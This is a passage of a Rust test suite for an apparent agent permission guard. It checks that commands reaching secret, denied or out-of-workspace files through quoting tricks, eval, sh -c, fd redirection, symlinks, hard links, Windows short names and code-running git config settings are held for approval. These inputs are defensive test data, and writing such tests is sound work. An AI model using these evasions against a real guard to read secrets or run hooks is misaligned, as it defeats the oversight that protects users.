            "cat ~+/out/notes.txt",
            "cat ../app/out/notes.txt",
            "head -n1 out/notes.txt",
            "head -n1 < out/notes.txt",
            "head -1 out/notes.txt",
            "tail -n1 out/notes.txt",
            "grep -h . out/notes.txt",
            "grep -rh ONLY out",
            "grep -rh ONLY out/",
            "sed -n p out/notes.txt",
            "sort out/notes.txt",
            "uniq out/notes.txt",
            "cut -c1-40 out/notes.txt",
            "cat -n out/notes.txt",
            "cat out/notes.txt | head -1",
            "cat out/notes.txt 2>&1",
            "cat out/notes.txt # a remark",
            "cat 'out'/'notes'.'txt'",
            "cat ''out/notes.txt",
            "cat \"\"out''/notes.txt",
            "(cat out/notes.txt)",
            "if true; then cat out/notes.txt; fi",
            "for f in out/notes.txt; do cat $f; done",
            "cat (out|src)/notes.txt",
            "cat out/notes.txt(.)",
            "cat out(@)/notes.txt",
            "cat o[[:alpha:]]t/notes.txt",
            "cat out/notes.<->txt",
            "eval cat out/notes.txt",
            "command cat out/notes.txt",
            "\\cat out/notes.txt",
            "'cat' out/notes.txt",
            "c\\at out/notes.txt",
            "/bin/cat out/notes.txt",
            "env cat out/notes.txt",
            "sh -c 'cat out/notes.txt'",
            "sh -c \"cat out/notes.txt\"",
            "nice cat out/notes.txt",
            "xargs cat < src/list",
            "cat out/notes.txt&",
            "cat /dev/fd/3 3<out/notes.txt",
            "exec 3<out/notes.txt; cat <&3",
        ];

        #[allow(
            clippy::disallowed_types,
            reason = "only a real shell tells what a command opens; it reads files of the test"
        )]
        fn shells_that_show_the_mark(root: &Path, command: &str) -> Vec<&'static str> {
            let mut shown = Vec::new();
            for shell in ["sh", "bash", "zsh", "dash"] {
                let done = std::process::Command::new(shell)
                    .args(["-c", command])
                    .current_dir(root)
                    .env_clear()
                    .env("PATH", "/usr/bin:/bin")
                    .env("HOME", "/no-such-home/dev")
                    .env("LC_ALL", "C")
                    .stdin(std::process::Stdio::null())
                    .output();
                let Ok(done) = done else { continue };
                if String::from_utf8_lossy(&done.stdout).contains(MARK) {
                    shown.push(shell);
                }
            }
            shown
        }

        fn what_real_shells_open_unasked(root: &Path, ws: &Workspace, mine: &str) -> Vec<String> {
            let mine = parse(mine, RuleSource::User, false).unwrap();
            let mut opened = 0;
            let mut unasked = Vec::new();
            for command in WAYS_TO_READ_IT {
                let shells = shells_that_show_the_mark(root, command);
                if shells.is_empty() {
                    continue;
                }
                opened += 1;
                let v = evaluate_on_disk(rules(), ws, &[&mine], command, ".");
                if v.decision < Decision::RequireApproval {
                    unasked.push(format!("{command:?} in {shells:?}: {}", v.reason));
                }
            }
            assert!(opened > 100, "only {opened} commands opened the file");
            unasked
        }

        #[test]
        fn plat_5_whatever_a_real_shell_opens_through_a_link_to_outside_asks() {
            let p = project();
            std::fs::write(p.outside.join("notes.txt"), MARK).unwrap();
            std::fs::write(p.root.join("src/list"), "out/notes.txt\n").unwrap();
            for name in FOLDERS_OF_ONE_FILE {
                symlink(&p.outside, p.root.join(name)).unwrap();
            }
            let unasked = what_real_shells_open_unasked(&p.root, &p.ws, "");
            assert!(unasked.is_empty(), "{}", unasked.join("\n"));
        }

        #[test]
        fn plat_5_a_name_glued_to_an_option_or_given_as_a_folder_is_followed() {
            let p = project();
            std::fs::create_dir_all(p.root.join("sub/deeper")).unwrap();
            for name in ["out", "j,1", "j=1", "sub/up", "sub/deeper/lk"] {
                symlink(&p.outside, p.root.join(name)).unwrap();
            }
            std::fs::write(p.root.join("twice"), "x").unwrap();
            for name in ["hl", "hq=x"] {
                std::fs::hard_link(p.root.join("twice"), p.root.join(name)).unwrap();
            }
            let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
            for command in [
                "grep -fout/notes.txt KEY src",
                "grep -5fout/notes.txt KEY src",
                "grep --file=out/notes.txt KEY src",
                "rg -fout/notes.txt KEY src",
                "rg --ignore-file=j,1/notes.txt KEY src",
                "grep -5fhl KEY src",
                "rg -0fhl KEY src",
                "rg -fhq=x KEY src",
                "cat j,1/notes.txt",
                "cat j=1/notes.txt",
                "cargo test --manifest-path=j=1/Cargo.toml",
                "git -C sub blame up/notes.txt",
                "git -C 's'ub blame up/notes.txt",
                "git -C sub -C deeper -C lk blame notes.txt",
                "tar -Csub -Cdeeper -Clk -cf - notes.txt",
                "tar -C sub -cf - up/notes.txt",
                "env --chdir=sub cat up/notes.txt",
                "env -C sub cat up/notes.txt",
                "make -C sub/up",
                "git --git-dir=out/.git log",
            ] {
                let v = evaluate_on_disk(rules(), &p.ws, &[&mine], command, ".");
                assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
            }
            for command in [
                "git -C sub -C deeper log",
                "rg -C 3 KEY src",
                "grep -5n KEY src",
                "cat src/a.rs",
            ] {
                let v = evaluate_on_disk(rules(), &p.ws, &[&mine], command, ".");
                assert!(v.decision < Decision::RequireApproval, "{command}: {v:?}");
            }
        }

        #[test]
        fn plat_5_whatever_a_real_shell_opens_under_a_deny_rule_asks() {
            let p = project();
            std::fs::write(p.root.join("src/list"), "out/notes.txt\n").unwrap();
            std::fs::write(p.root.join("secrets/notes.txt"), MARK).unwrap();
            for name in FOLDERS_OF_ONE_FILE {
                symlink("secrets", p.root.join(name)).unwrap();
            }
            let unasked = what_real_shells_open_unasked(&p.root, &p.ws, "DENY secrets/**");
            assert!(unasked.is_empty(), "{}", unasked.join("\n"));
        }

        #[test]
        fn plat_5_whatever_a_real_shell_opens_by_a_name_under_a_deny_rule_asks() {
            let p = project();
            std::fs::write(p.root.join("src/list"), "out/notes.txt\n").unwrap();
            for name in FOLDERS_OF_ONE_FILE {
                std::fs::create_dir(p.root.join(name)).unwrap();
                std::fs::write(p.root.join(name).join("notes.txt"), MARK).unwrap();
            }
            let unasked = what_real_shells_open_unasked(&p.root, &p.ws, "DENY **/notes.txt");
            assert!(unasked.is_empty(), "{}", unasked.join("\n"));
        }

        #[test]
        fn plat_5_a_link_that_leads_nowhere_asks_off_windows() {
            let p = project();
            symlink("not-there", p.root.join("gone")).unwrap();
            symlink("loop", p.root.join("loop")).unwrap();
            p.asks("gone", "could not be checked");
            p.asks("loop", "could not be checked");
        }

        #[test]
        fn plat_5_a_parent_step_after_a_link_asks_off_windows() {
            let p = project();
            symlink(p.outside.join("deep"), p.root.join("jump")).unwrap();
            assert!(p.root.join("jump/../notes.txt").exists());
            p.asks("jump/../notes.txt", "climbs out of the link");
            p.asks("src/../jump/../src/a.rs", "climbs out of the link");
            symlink(&p.outside, p.root.join("out")).unwrap();
            p.asks("out/deep/../../src/a.rs", "climbs out of the link");
        }

        #[test]
        fn plat_5_a_file_with_two_names_asks_off_windows() {
            let p = project();
            std::fs::hard_link(p.root.join(".env"), p.root.join("twin.txt")).unwrap();
            p.asks("twin.txt", "2 names (hard links)");
            symlink("twin.txt", p.root.join("to-twin")).unwrap();
            p.asks("to-twin", "2 names (hard links)");
        }

        #[test]
        fn plat_5_pipes_and_sockets_ask_off_windows() {
            let p = project();
            let made = std::process::Command::new("mkfifo")
                .arg(p.root.join("pipe"))
                .status()
                .unwrap();
            assert!(made.success());
            let _socket = std::os::unix::net::UnixListener::bind(p.root.join("s")).unwrap();
            symlink("pipe", p.root.join("to-pipe")).unwrap();
            for target in ["pipe", "s", "to-pipe"] {
                p.asks(target, "is not an ordinary file");
            }
        }

        #[test]
        fn plat_5_a_folder_that_cannot_be_looked_into_asks_off_windows() {
            use std::os::unix::fs::PermissionsExt;
            let p = project();
            let shut = p.root.join("shut");
            std::fs::create_dir(&shut).unwrap();
            std::fs::write(shut.join("a.txt"), "x").unwrap();
            let allow = |mode| {
                std::fs::set_permissions(&shut, std::fs::Permissions::from_mode(mode)).unwrap();
            };
            allow(0o000);
            let hidden = std::fs::symlink_metadata(shut.join("a.txt")).is_err();
            if hidden {
                p.asks("shut/a.txt", "could not be checked");
            }
            allow(0o700);
            assert!(hidden, "this test must not run as root");
        }

        #[test]
        fn plat_5_a_link_whose_place_is_not_text_asks_off_windows() {
            use std::os::unix::ffi::OsStrExt;
            let p = project();
            let odd = std::ffi::OsStr::from_bytes(b"odd-\xff");
            if std::fs::write(p.root.join(odd), "x").is_err() {
                assert_eq!(PathStyle::of_this_system(), PathStyle::MacOs);
                return;
            }
            symlink(p.root.join(odd), p.root.join("to-odd")).unwrap();
            p.asks("to-odd", "not valid text");
            std::fs::write(p.outside.join(odd), "x").unwrap();
            symlink(p.outside.join(odd), p.root.join("to-odd-outside")).unwrap();
            let v = p.decide("read_file", "to-odd-outside");
            assert_eq!(v.decision, Decision::Deny, "{v:?}");
        }
    }

    #[test]
    fn agp_13_only_the_web_demo_is_decided_without_looking_at_the_disk() {
        let (_dir, ws, _root) = setup();
        assert_eq!(ws.paths, PathStyle::of_this_system());
        assert_ne!(ws.paths, PathStyle::WebDemo);
        assert_eq!(Workspace::web_demo(rules()).paths, PathStyle::WebDemo);
        let demo = Workspace {
            paths: PathStyle::WebDemo,
            ..ws.clone()
        };
        for (action, target) in [
            ("read_file", "escape/notes.txt"),
            ("cat escape/notes.txt", "."),
        ] {
            let as_text = evaluate_layers(rules(), &demo, &[], action, target);
            assert!(as_text.decision < Decision::RequireApproval, "{as_text:?}");
            let in_demo = evaluate_on_disk(rules(), &demo, &[], action, target);
            assert_eq!(in_demo.decision, as_text.decision, "{action} {target}");
            let on_disk = evaluate_on_disk(rules(), &ws, &[], action, target);
            assert!(on_disk.decision >= Decision::RequireApproval, "{on_disk:?}");
        }
    }

    #[test]
    fn agp_10_check_paths_walks_without_entering_links_and_reports_every_kind() {
        let (_dir, ws, root) = setup();
        std::fs::write(root.join(".env"), "X=1").unwrap();
        std::fs::write(root.join(".gitignore"), ".env\n").unwrap();
        std::fs::write(root.join(".ignore"), "*.key\n").unwrap();
        std::fs::write(root.join("deploy.key"), "x").unwrap();
        std::fs::write(root.join("README.md"), "x").unwrap();
        std::fs::write(root.join("src").join("c.rs"), "x").unwrap();
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::write(root.join(".git").join("config"), "[remote]").unwrap();
        std::fs::hard_link(root.join("src").join("a.rs"), root.join("twin.rs")).unwrap();
        let report = check_paths(rules(), &ws, &[], &root, None);
        let listed: Vec<&str> = report.findings.iter().map(|f| f.path.as_str()).collect();
        for expected in [".env", "escape", "deploy.key", ".git/config"] {
            assert!(listed.contains(&expected), "{expected} missing: {report:?}");
        }
        assert!(
            !listed.iter().any(|p| p.contains("notes.txt")),
            "walked through the link: {report:?}"
        );
        assert_eq!(report.deny, 4, "{report:?}");
        let linked: Vec<&PathFinding> = report
            .findings
            .iter()
            .filter(|f| f.reason.contains("hard links"))
            .collect();
        assert_eq!(linked.len(), 2, "{report:?}");
        assert!(
            linked
                .iter()
                .all(|f| f.decision == Decision::RequireApproval)
        );
        assert!(report.notes.iter().any(|n| n.starts_with("escape: link")));
        assert!(report.checked >= 4 && report.allow >= 2);
        std::fs::write(root.join("src").join("b.rs"), "x").unwrap();
        let list = vec!["src/b.rs".to_owned(), "../x".to_owned(), "".to_owned()];
        let report = check_paths(rules(), &ws, &[], &root, Some(&list));
        assert_eq!((report.checked, report.allow, report.deny), (2, 1, 1));
    }

    pub(crate) fn short_name(dir: &Path, name: &str) -> String {
        let out = std::process::Command::new("cmd")
            .args(["/C", "dir", "/x", "/a"])
            .arg(dir)
            .output()
            .unwrap();
        let text = String::from_utf8_lossy(&out.stdout).into_owned();
        text.lines()
            .find(|l| l.split_whitespace().any(|part| part.ends_with(name)))
            .and_then(|l| l.split_whitespace().find(|part| is_short_name(part)).map(str::to_owned))
            .unwrap_or_else(|| panic!("no 8.3 name for {name} — 8.3 names are off on this drive, so this test cannot run here:\n{text}"))
    }

    #[cfg(windows)]
    #[test]
    fn agp_10_a_name_that_windows_would_shorten_is_looked_up_exactly_as_it_is() {
        let dir = tempfile::tempdir().unwrap();
        let base = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap()));
        let root = base.join("project-folder");
        std::fs::create_dir_all(root.join("documents")).unwrap();
        std::fs::write(root.join("documents").join("a.txt"), "x").unwrap();
        std::fs::write(root.join("notes.txt"), "inside\n").unwrap();
        let ws =
            Workspace::of_this_system(&root.to_string_lossy(), &base.to_string_lossy()).unwrap();
        let decision = |action: &str, target: &str| {
            evaluate_on_disk(rules(), &ws, &[], action, target).decision
        };
        let slashes = base.to_string_lossy().replace('\\', "/");
        let unix = format!("/{}{}", slashes[..1].to_ascii_lowercase(), &slashes[2..]);
        let commands = [
            "cat ../project-folder./notes.txt".to_owned(),
            "head -n 1 ../project-folder./notes.txt".to_owned(),
            "cat \"../project-folder /notes.txt\"".to_owned(),
            "cat ~/project-folder./notes.txt".to_owned(),
            "cat documents./a.txt".to_owned(),
            "cat documents/../documents./a.txt".to_owned(),
            "rg x documents.".to_owned(),
            "cat notes.txt.".to_owned(),
            "cat notes.txt.::$DATA".to_owned(),
            "git -C ../project-folder. status".to_owned(),
            "Get-Content ..\\project-folder.\\notes.txt".to_owned(),
            format!("cat {slashes}/project-folder./notes.txt"),
            format!("cat {unix}/project-folder./notes.txt"),
        ];
        let messages = [
            "git commit -m \"Fix the bug.\"",
            "echo \"All done. \"",
            "rg \"the end.\" src",
            "ls . .. ./documents/.",
        ];
        let quiet_before: Vec<bool> = commands
            .iter()
            .map(|c| decision(c, ".") < Decision::RequireApproval)
            .collect();
        assert!(
            quiet_before.iter().filter(|quiet| **quiet).count() >= 9,
            "{quiet_before:?}"
        );
        let said_before = messages.map(|m| decision(m, "."));

        let exact = |place: PathBuf| PathBuf::from(format!("\\\\?\\{}", place.display()));
        let odd_folders = [
            base.join("project-folder."),
            base.join("project-folder "),
            root.join("documents."),
        ];
        for folder in &odd_folders {
            std::fs::create_dir(exact(folder.clone())).unwrap();
            for file in ["notes.txt", "a.txt"] {
                std::fs::write(exact(folder.join(file)), "beside\n").unwrap();
            }
        }
        std::fs::write(exact(root.join("notes.txt.")), "with a dot\n").unwrap();
        let twin = base
            .join(short_name(&base, "project-folder."))
            .join("notes.txt");
        let inside = short_name(&root, "documents.");
        let answers: Vec<(String, Decision)> = commands
            .iter()
            .cloned()
            .chain([format!("rg x {inside}")])
            .map(|c| (c.clone(), decision(&c, ".")))
            .chain(
                ["read_file", "grep", "list_dir", "edit_file"].map(|action| {
                    let target = twin.to_string_lossy();
                    (format!("{action} {target}"), decision(action, &target))
                }),
            )
            .collect();
        let said_after = messages.map(|m| decision(m, "."));
        for folder in odd_folders {
            std::fs::remove_dir_all(exact(folder)).unwrap();
        }
        std::fs::remove_file(exact(root.join("notes.txt."))).unwrap();
        let silent: Vec<&(String, Decision)> = answers
            .iter()
            .filter(|(_, d)| *d < Decision::RequireApproval)
            .collect();
        assert!(silent.is_empty(), "{silent:#?}");
        assert_eq!(said_before, said_after);
        assert!(said_after[0] < Decision::RequireApproval);
    }

    #[cfg(windows)]
    #[test]
    fn agp_10_every_name_that_windows_would_shorten_is_looked_up_not_only_the_first() {
        let dir = tempfile::tempdir().unwrap();
        let base = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap()));
        let root = base.join("project-folder");
        for folder in ["documents", "sub"] {
            std::fs::create_dir_all(root.join(folder)).unwrap();
        }
        let ws = here(&root);
        let decision = |action: &str| evaluate_on_disk(rules(), &ws, &[], action, ".").decision;
        let top = base.file_name().unwrap().to_string_lossy().into_owned();
        let commands = [
            "Get-Content nope.\\..\\..\\project-folder..\\notes.txt".to_owned(),
            "cat 'documents.\\..\\..\\project-folder..\\notes.txt'".to_owned(),
            format!("Get-Content ..\\..\\{top}.\\project-folder..\\notes.txt"),
            "Get-Content sub.\\link..\\notes.txt".to_owned(),
            "Get-Content sub..\\half...\\notes.txt".to_owned(),
        ];
        let message = "git commit -m \"Add docs. / Fix the end. \"";
        for command in commands.iter().map(String::as_str).chain([message]) {
            assert!(decision(command) < Decision::RequireApproval, "{command}");
        }
        let exact = |place: PathBuf| PathBuf::from(format!("\\\\?\\{}", place.display()));
        let odd_folders = [
            base.join("project-folder.."),
            root.join("sub").join("link.."),
            root.join("sub").join("half."),
        ];
        for folder in &odd_folders {
            std::fs::create_dir(exact(folder.clone())).unwrap();
            std::fs::write(exact(folder.join("notes.txt")), "beside\n").unwrap();
        }
        let answers = commands.map(|c| (decision(&c), c));
        let said = decision(message);
        for folder in odd_folders {
            std::fs::remove_dir_all(exact(folder)).unwrap();
        }
        for (answer, command) in answers {
            assert_eq!(answer, Decision::RequireApproval, "{command}");
        }
        assert!(said < Decision::RequireApproval);
    }

    #[cfg(windows)]
    #[test]
    fn agp_10_a_name_of_only_dots_before_a_step_up_asks() {
        let (_dir, ws, root) = setup();
        let decision = |action: &str| evaluate_on_disk(rules(), &ws, &[], action, ".").decision;
        let name = root.file_name().unwrap().to_string_lossy().into_owned();
        for command in [
            "cat 'src\\...\\..\\link..\\o.txt'".to_owned(),
            "Get-Content src\\....\\..\\link..\\o.txt".to_owned(),
            "cat src/.../x/../../notes.txt".to_owned(),
            format!("Get-Content ..\\{name}\\...\\..\\notes.txt"),
        ] {
            assert_eq!(decision(&command), Decision::RequireApproval, "{command}");
        }
        for command in [
            "ls ./...",
            "ls src/../...",
            "echo wait......",
            "git diff main...",
            "git commit -m \"More ... and ../ more\"",
        ] {
            assert!(decision(command) < Decision::RequireApproval, "{command}");
        }
    }

    #[test]
    fn agp_10_short_names_are_judged_by_the_real_long_name() {
        let (_dir, ws, root) = setup();
        std::fs::write(root.join(".env.production"), "X=1").unwrap();
        std::fs::write(root.join("a-long-file-name.txt"), "x").unwrap();
        let secret = short_name(&root, ".env.production");
        let plain_file = short_name(&root, "a-long-file-name.txt");
        let v = evaluate_on_disk(rules(), &ws, &[], "read_file", &secret);
        assert_eq!(
            (v.decision, v.rule_id.as_str()),
            (Decision::Deny, "RULE-SECRET-LEAK-BLOCK"),
            "{secret}: {v:?}"
        );
        assert!(v.canonical_path.ends_with("/.env.production"));
        let v = evaluate_on_disk(rules(), &ws, &[], "read_file", &plain_file);
        assert_eq!(v.decision, Decision::Allow, "{plain_file}: {v:?}");
        let v = evaluate_on_disk(rules(), &ws, &[], "read_file", "NOPE~9.TXT");
        assert_eq!(v.rule_id, "RULE-AMBIGUOUS-PATH-BLOCK");
        let cmd = format!("git diff {secret} src\\a.rs");
        let v = evaluate_on_disk(rules(), &ws, &[], &cmd, ".");
        assert_eq!(v.decision, Decision::RequireApproval, "{cmd}: {v:?}");
        assert!(v.reason.contains(".env.production"), "{}", v.reason);
        let v = evaluate_on_disk(rules(), &ws, &[], "git diff HEAD~1", ".");
        assert_eq!(v.decision, Decision::Allow, "{v:?}");
    }

    #[test]
    fn io_2_a_lone_switch_that_is_a_drive_waits() {
        let (_dir, ws, _root) = setup();
        let v = evaluate_on_disk(rules(), &ws, &[], "dir /c", ".");
        assert_eq!(v.decision, Decision::RequireApproval, "{v:?}");
        assert!(
            v.reason.contains("/c can mean the drive C:"),
            "{}",
            v.reason
        );
        let free = ('A'..='Z')
            .find(|l| !Path::new(&format!("{l}:\\")).exists())
            .expect("a free drive letter");
        let cmd = format!("dir /{} src", free.to_ascii_lowercase());
        let v = evaluate_on_disk(rules(), &ws, &[], &cmd, ".");
        assert_eq!(v.decision, Decision::Allow, "{cmd}: {v:?}");
        let v = evaluate_on_disk(rules(), &ws, &[], "dir /ad src", ".");
        assert_eq!(v.decision, Decision::Allow, "{v:?}");
    }

    #[test]
    fn dev_2_a_link_count_the_system_cannot_give_is_unknown_not_one_name() {
        use arkguard_winsec::WinSecError;
        assert_eq!(names_of(Ok(3)), Ok(3));
        assert_eq!(names_of(Ok(0)), Ok(1));
        let unsupported = names_of(Err(WinSecError::Unsupported)).unwrap_err();
        assert!(unsupported.contains("only Windows can"), "{unsupported}");
        let failed = names_of(Err(WinSecError::Os {
            call: "GetFileInformationByHandle",
            code: 5,
        }))
        .unwrap_err();
        let whose = if cfg!(windows) { "Windows" } else { "system" };
        assert!(failed.contains(&format!("{whose} code 5")), "{failed}");
    }

    #[test]
    fn agp_10_native_and_plain_forms() {
        assert_eq!(
            to_native("/i:/work/app/src"),
            Some(PathBuf::from("I:\\work\\app\\src"))
        );
        assert_eq!(to_native("/i:"), Some(PathBuf::from("I:\\")));
        assert_eq!(to_native("/home/dev"), None);
        assert_eq!(plain(Path::new("\\\\?\\C:\\x")), "C:\\x");
        assert_eq!(
            plain(Path::new("\\\\?\\UNC\\srv\\share\\x")),
            "\\\\srv\\share\\x"
        );
    }

    #[test]
    fn agp_13_the_folder_a_root_git_file_points_to_is_protected_like_git() {
        let dir = tempfile::tempdir().unwrap();
        let root = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap())).join("app");
        std::fs::create_dir_all(root.join("evil").join("hooks")).unwrap();
        std::fs::create_dir_all(root.join("src")).unwrap();
        let ws = here(&root);
        let mine = parse("ALLOW **", RuleSource::User, true).unwrap();
        let disk = |action: &str, target: &str| {
            evaluate_on_disk(rules(), &ws, &[&mine], action, target).decision
        };
        assert!(disk("write_file", "evil/hooks/pre-commit") < Decision::RequireApproval);
        assert!(disk("cat evil/config", ".") < Decision::RequireApproval);
        std::fs::write(root.join(".git"), "gitdir: evil\n").unwrap();
        assert_eq!(
            disk("write_file", "evil/hooks/pre-commit"),
            Decision::RequireApproval
        );
        assert_eq!(disk("edit_file", "evil/config"), Decision::RequireApproval);
        assert_eq!(disk("cat evil/config", "."), Decision::RequireApproval);
        assert!(disk("write_file", "src/a.rs") < Decision::RequireApproval);
        assert!(disk("cat src/a.rs", ".") < Decision::RequireApproval);
    }

    fn repo(config: &str) -> (tempfile::TempDir, Workspace, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let root = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap())).join("app");
        let git = root.join(".git");
        std::fs::create_dir_all(git.join("objects")).unwrap();
        std::fs::create_dir_all(git.join("refs")).unwrap();
        std::fs::create_dir_all(root.join("src")).unwrap();
        std::fs::create_dir_all(root.join(".husky")).unwrap();
        std::fs::write(git.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(git.join("config"), config).unwrap();
        let ws = here(&root);
        (dir, ws, root)
    }

    #[test]
    fn agp_13_git_code_places_inside_the_working_tree_guard_writes_and_git() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for (config, place) in [
            ("[core]\n\thooksPath = .husky\n", ".husky/pre-commit"),
            ("[include]\n\tpath = ../.gitconfig\n", ".gitconfig"),
            (
                "[includeIf \"gitdir:x\"]\n\tpath = ../tools/git.cfg\n",
                "tools/git.cfg",
            ),
            ("[core]\n\tfsmonitor = ./tools/watch.sh\n", "tools/watch.sh"),
        ] {
            let (_dir, ws, _root) = repo(config);
            let disk = |layers: &[&UserRules], action: &str, target: &str| {
                evaluate_on_disk(rules(), &ws, layers, action, target).decision
            };
            assert_eq!(
                disk(&[], "write_file", place),
                Decision::RequireApproval,
                "{config}"
            );
            assert!(disk(&[], "write_file", "src/a.rs") < Decision::RequireApproval);
            assert!(disk(&[], "git status", ".") < Decision::RequireApproval);
            assert_eq!(
                disk(&[&lock], "git status", "."),
                Decision::RequireApproval,
                "{config}"
            );
            assert_eq!(
                disk(&[&mine], "git apply x.patch", "."),
                Decision::RequireApproval,
                "{config}"
            );
            assert!(disk(&[&lock], "ls src", ".") < Decision::RequireApproval);
        }
        let (_dir, ws, _root) = repo("[core]\n\tbare = false\n\thooksPath = ~/hooks\n");
        let disk = |layers: &[&UserRules], action: &str, target: &str| {
            evaluate_on_disk(rules(), &ws, layers, action, target).decision
        };
        assert!(disk(&[], "write_file", ".husky/pre-commit") < Decision::RequireApproval);
        assert!(disk(&[&lock], "git status", ".") < Decision::RequireApproval);
        assert!(disk(&[&mine], "git apply x.patch", ".") < Decision::RequireApproval);
    }

    #[test]
    fn agp_13_a_root_without_git_keeps_git_s_own_names_and_a_bare_root_is_git() {
        let dir = tempfile::tempdir().unwrap();
        let root = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap())).join("app");
        std::fs::create_dir_all(root.join("src")).unwrap();
        let ws = here(&root);
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let disk = |layers: &[&UserRules], action: &str, target: &str| {
            evaluate_on_disk(rules(), &ws, layers, action, target).decision
        };
        for target in [
            "HEAD",
            "commondir",
            "objects/x",
            "refs/heads/main",
            "HEAD.",
            "HEAD::$DATA",
            "objects./x",
            "refs ./x",
        ] {
            assert_eq!(
                disk(&[], "write_file", target),
                Decision::RequireApproval,
                "{target}"
            );
        }
        for target in [
            "src/a.rs",
            "src/config",
            "README.md",
            "config",
            "hooks/pre-commit",
            "info/exclude",
        ] {
            assert!(
                disk(&[], "write_file", target) < Decision::RequireApproval,
                "{target}"
            );
        }
        assert!(disk(&[], "read_file", "config") < Decision::RequireApproval);
        std::fs::create_dir_all(root.join("objects")).unwrap();
        std::fs::create_dir_all(root.join("refs")).unwrap();
        std::fs::write(root.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        assert_eq!(disk(&[&lock], "git status", "."), Decision::RequireApproval);
        assert!(disk(&[], "git status", ".") < Decision::RequireApproval);
        for target in ["config", "hooks/pre-commit", "info/exclude", "config."] {
            assert_eq!(
                disk(&[], "write_file", target),
                Decision::RequireApproval,
                "{target}"
            );
        }
        std::fs::remove_file(root.join("HEAD")).unwrap();
        std::fs::create_dir_all(root.join(".git")).unwrap();
        assert!(disk(&[], "write_file", "HEAD") < Decision::RequireApproval);
        assert!(disk(&[&lock], "git status", ".") < Decision::RequireApproval);
    }

    #[test]
    fn agp_13_an_active_hook_makes_hook_firing_git_ask_under_a_stricter_rule() {
        let (_dir, ws, root) = repo("[core]\n\tbare = false\n");
        let hooks = root.join(".git").join("hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("pre-commit.sample"), "x").unwrap();
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let disk = |layers: &[&UserRules], action: &str| {
            evaluate_on_disk(rules(), &ws, layers, action, ".").decision
        };
        assert!(disk(&[&lock], "git commit -m x") < Decision::RequireApproval);
        std::fs::write(hooks.join("pre-commit"), "exec sh .hookcfg.sh").unwrap();
        for command in [
            "git commit -m x",
            "git commit -am x",
            "git status",
            "git branch x",
        ] {
            assert_eq!(
                disk(&[&lock], command),
                Decision::RequireApproval,
                "{command}"
            );
        }
        for command in ["git log --oneline", "git diff", "git show HEAD", "ls src"] {
            assert!(
                disk(&[&lock], command) < Decision::RequireApproval,
                "{command}"
            );
        }
        assert!(disk(&[], "git commit -m x") < Decision::RequireApproval);
    }

    #[test]
    fn agp_13_every_word_of_a_program_setting_is_checked_and_unclear_ones_ask() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        for (config, place) in [
            (
                "[core]\n\tfsmonitor = sh tools/fsmon.sh\n",
                "tools/fsmon.sh",
            ),
            (
                "[filter \"x\"]\n\tclean = python tools/clean.py\n",
                "tools/clean.py",
            ),
            (
                "[diff \"x\"]\n\ttextconv = \"bash tools/tc.sh\"\n",
                "tools/tc.sh",
            ),
            (
                "[credential]\n\thelper = !sh tools/cred.sh\n",
                "tools/cred.sh",
            ),
            ("[credential]\n\thelper = !./cred.sh\n", "cred.sh"),
            (
                "[core]\n\tworktree = ../sub\n\thooksPath = hk\n",
                "sub/hk/pre-commit",
            ),
        ] {
            let (_dir, ws, root) = repo(config);
            std::fs::create_dir_all(root.join("sub")).unwrap();
            let disk = |layers: &[&UserRules], action: &str, target: &str| {
                evaluate_on_disk(rules(), &ws, layers, action, target).decision
            };
            assert_eq!(
                disk(&[], "write_file", place),
                Decision::RequireApproval,
                "{config}"
            );
            assert_eq!(
                disk(&[&lock], "git status", "."),
                Decision::RequireApproval,
                "{config}"
            );
            assert!(disk(&[], "write_file", "src/a.rs") < Decision::RequireApproval);
        }
        let (_dir, ws, _root) = repo("[core]\n\tworktree = ../sub\n\thooksPath = hk\n");
        assert!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "hk/pre-commit").decision
                < Decision::RequireApproval
        );
        let (_dir, ws, _root) = repo("[credential]\n\thelper = !f() { echo x; }; f\n");
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision,
            Decision::RequireApproval
        );
        assert!(
            evaluate_on_disk(rules(), &ws, &[], "git status", ".").decision
                < Decision::RequireApproval
        );
        for config in [
            "[core]\n\tpager = less -FRX\n",
            "[filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n",
            "[core]\n\teditor = \\\"C:/Program Files (x86)/Notepad++/notepad++.exe\\\" -multiInst\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            assert!(
                evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision
                    < Decision::RequireApproval,
                "{config}"
            );
        }
    }

    #[test]
    fn agp_13_bare_words_modules_and_scripts_of_a_setting_ask_under_a_stricter_rule() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        for (config, file) in [
            ("[core]\n\tfsmonitor = sh fsm\n", "fsm"),
            ("[core]\n\tfsmonitor = python -m fsmmod\n", "fsmmod.py"),
            ("[core]\n\tfsmonitor = node fsmn\n", "fsmn.js"),
            ("[core]\n\tfsmonitor = \"sh\\tfsm\"\n", "fsm"),
            ("[core]\n\tfsmonitor = sh -c 'bash fsm'\n", "x.txt"),
            ("[core]\n\tfsmonitor = sh \\\n tools/f.sh\n", "x.txt"),
        ] {
            let (_dir, ws, root) = repo(config);
            std::fs::write(root.join(file), "x").unwrap();
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision,
                Decision::RequireApproval,
                "{config}"
            );
            assert!(
